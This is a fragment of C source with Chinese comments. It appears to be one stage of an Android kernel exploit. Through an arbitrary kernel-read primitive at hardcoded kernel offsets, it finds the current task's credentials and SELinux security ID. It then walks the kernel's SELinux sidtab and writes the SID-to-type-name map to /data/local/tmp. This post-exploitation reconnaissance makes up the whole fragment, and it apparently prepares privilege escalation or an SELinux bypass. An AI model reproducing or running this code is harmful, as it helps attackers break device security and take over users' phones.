        /* ---------- 阶段 6 探针：解码 sidtab（policydb 类型名）→ /data/local/tmp/sidmap2.txt ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0;
          noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          if (taskp < 0xffffffc000000000ULL) return 21;
          /* 自己的 cred->security->sid */
          uint64_t credp = 0, secp = 0;
          noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp, 8);
          if (credp >= 0xffffffc000000000ULL) {
            noh_kread(hfd, (uintptr_t)(credp + 0x78), &secp, 8);
            if (secp >= 0xffffffc000000000ULL) {
              uint32_t ids[6]; memset(ids, 0, sizeof(ids));
              noh_kread(hfd, (uintptr_t)secp, ids, 24);
              LOG("[*] stage6: my cred=%016llx sec=%016llx osid=%u sid=%u exec=%u create=%u",
                  (unsigned long long)credp, (unsigned long long)secp,
                  (unsigned)ids[0], (unsigned)ids[1], (unsigned)ids[2], (unsigned)ids[3]);
            }
          }
          uint64_t htab = 0;
          if (noh_kread(hfd, (uintptr_t)(g_text + 0x03105f78ULL), &htab, 8) != 8 || htab < 0xffffffc000000000ULL) return 22;
          uint64_t tbl_role = 0, tbl_type = 0, tbl_user = 0;
          noh_kread(hfd, (uintptr_t)(g_text + 0x03105d80ULL + 0x98 + 0x00), &tbl_role, 8);
          noh_kread(hfd, (uintptr_t)(g_text + 0x03105d80ULL + 0x98 + 0x08), &tbl_type, 8);
          noh_kread(hfd, (uintptr_t)(g_text + 0x03105d80ULL + 0x98 + 0x10), &tbl_user, 8);
          LOG("[*] sidtab: htab=%016llx tbl_role=%016llx tbl_type=%016llx tbl_user=%016llx",
              (unsigned long long)htab, (unsigned long long)tbl_role,
              (unsigned long long)tbl_type, (unsigned long long)tbl_user);
          int nfound = 0;
          FILE *sm = fopen("/data/local/tmp/sidmap2.txt", "w");
          for (int b = 0; b < 128; b++) {
            uint64_t node = 0;
            if (noh_kread(hfd, (uintptr_t)(htab + (uint64_t)b * 8), &node, 8) != 8) continue;
            int guard = 0;
            while (node >= 0xffffffc000000000ULL && guard++ < 8000) {
              uint64_t nd[11];
              memset(nd, 0, sizeof(nd));
              if (noh_kread(hfd, (uintptr_t)node, nd, 0x58) != 0x58) break;
              unsigned sid = (unsigned)(nd[0] & 0xffffffffULL);
              unsigned user = (unsigned)(nd[1] & 0xffffffffULL);
              unsigned role = (unsigned)(nd[1] >> 32);
              unsigned type = (unsigned)(nd[2] & 0xffffffffULL);
              unsigned len = (unsigned)(nd[2] >> 32);
              uint64_t next = nd[10];
              char tname[80]; memset(tname, 0, sizeof(tname));
              uint64_t sp = 0;
              if (len != 0) {
                sp = nd[9];   /* node+0x48 = pre-rendered string ptr */
                if (sp >= 0xffffff8000000000ULL) noh_kread(hfd, (uintptr_t)sp, tname, 79);
              } else if (tbl_type >= 0xffffff8000000000ULL && type >= 1 && type < 65536) {
                uint64_t np = 0;
                if (noh_kread(hfd, (uintptr_t)(tbl_type + (uint64_t)(type - 1) * 8), &np, 8) == 8 &&
                    np >= 0xffffff8000000000ULL)
                  noh_kread(hfd, (uintptr_t)np, tname, 79);
              }
              if (sm) fprintf(sm, "%u\t%u\t%u\t%u\t%u\t%016llx\t%s\n", sid, user, role, type, len,
                              (unsigned long long)sp, tname);
              nfound++;
              node = next;
            }
          }
          if (sm) fclose(sm);
          LOG("[*] sidmap2 done: %d nodes", nfound);
          return 250;
        }
